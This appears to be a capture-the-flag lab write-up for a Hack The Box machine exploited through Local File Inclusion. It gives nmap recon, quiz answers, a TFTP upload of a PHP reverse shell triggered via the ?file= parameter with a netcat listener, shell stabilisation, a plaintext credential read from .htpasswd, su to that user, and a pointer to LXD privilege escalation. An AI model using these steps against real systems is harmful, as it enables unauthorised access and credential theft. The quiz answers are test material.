---
tags: [ctf, htb, lfi, linux]
date: 2026-04-12
type: lab
platform: HTB
difficulty: very-easy
---

IP Address: 10.129.25.23

# Initial Recon
``` shell
└──╼ [★]$ sudo nmap -sU -T4 -max-rate 5000 -vv -oN initial_recon.txt 10.129.25.23
```

## Results:
### UDP
``` shell
PORT      STATE         SERVICE REASON
68/udp    open|filtered dhcpc   no-response
69/udp    open|filtered tftp    no-response
1021/udp  open|filtered exp1    no-response
10000/udp open|filtered ndmp    no-response
16739/udp open|filtered unknown no-response
16779/udp open|filtered unknown no-response
17185/udp open|filtered wdbrpc  no-response
18156/udp open|filtered unknown no-response
19489/udp open|filtered unknown no-response
20842/udp open|filtered unknown no-response
20851/udp open|filtered unknown no-response
45818/udp open|filtered unknown no-response
49194/udp open|filtered unknown no-response
51255/udp open|filtered unknown no-response
54925/udp open|filtered unknown no-response
```

### TCP
```
PORT   STATE SERVICE REASON         VERSION
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.29 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
| http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_Requested resource was http://10.129.25.23/?file=home.php
|_http-server-header: Apache/2.4.29 (Ubuntu)
```

1. What service is running on the target machine over UDP? Ans: TFTP
2. What class of vulnerability is the webpage that is hosted on port 80 vulnerable to? Give the full name, not an acronym. Ans: Local File Inclusion
3. What is the default system folder that TFTP uses to store files? Ans: /var/lib/tftpboot/

# Sending reverse shell
Using reverse shell, upload shell using curl:
``` shell
curl -T shell.php tftp://{IP_Addr}/
```

And activate a listener:
``` shell
nc -lvp 9001
```

To activate shell, visit URL using `http://10.129.25.23/?file=/var/lib/tftpboot/shell.php`

```
listening on [any] 9001 ...
10.129.25.23: inverse host lookup failed: Unknown host
connect to [10.10.14.134] from (UNKNOWN) [10.129.25.23] 54562
Linux included 4.15.0-151-generic #157-Ubuntu SMP Fri Jul 9 23:07:57 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux
 07:55:14 up  1:26,  0 users,  load average: 0.00, 0.00, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
sh: 0: can't access tty; job control turned off
$
```

Stabilize shell:
``` shell
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
```

# Enumerate
Looking at /var/www/html:
``` shell
www-data@included:/var/www/html$ ls -la

total 88
drwxr-xr-x 4 root     root      4096 Oct 13  2021 .
drwxr-xr-x 3 root     root      4096 Apr 23  2021 ..
-rw-r--r-- 1 www-data www-data   212 Apr 23  2021 .htaccess
-rw-r--r-- 1 www-data www-data    17 Apr 23  2021 .htpasswd
-rw-r--r-- 1 www-data www-data 13828 Apr 29  2014 default.css
drwxr-xr-x 2 www-data www-data  4096 Apr 23  2021 fonts
-rw-r--r-- 1 www-data www-data 20448 Apr 29  2014 fonts.css
-rw-r--r-- 1 www-data www-data  3704 Oct 13  2021 home.php
drwxr-xr-x 2 www-data www-data  4096 Apr 23  2021 images
-rw-r--r-- 1 www-data www-data   145 Oct 13  2021 index.php
-rw-r--r-- 1 www-data www-data 17187 Apr 29  2014 license.txt

www-data@included:/var/www/html$ cat .htpasswd
mike:Sheffield19
```

Credential harvested: mike:Sheffield19

After harvested, trying su to mike:
``` shell
www-data@included:/var/www/html$ su mike
su mike
Password: Sheffield19

mike@included:/var/www/html$
```

# Priv Esc
Use LXC: https://hacktricks.wiki/en/linux-hardening/privilege-escalation/interesting-groups-linux-pe/lxd-privilege-escalation.html#lxdlxc-group---privilege-escalation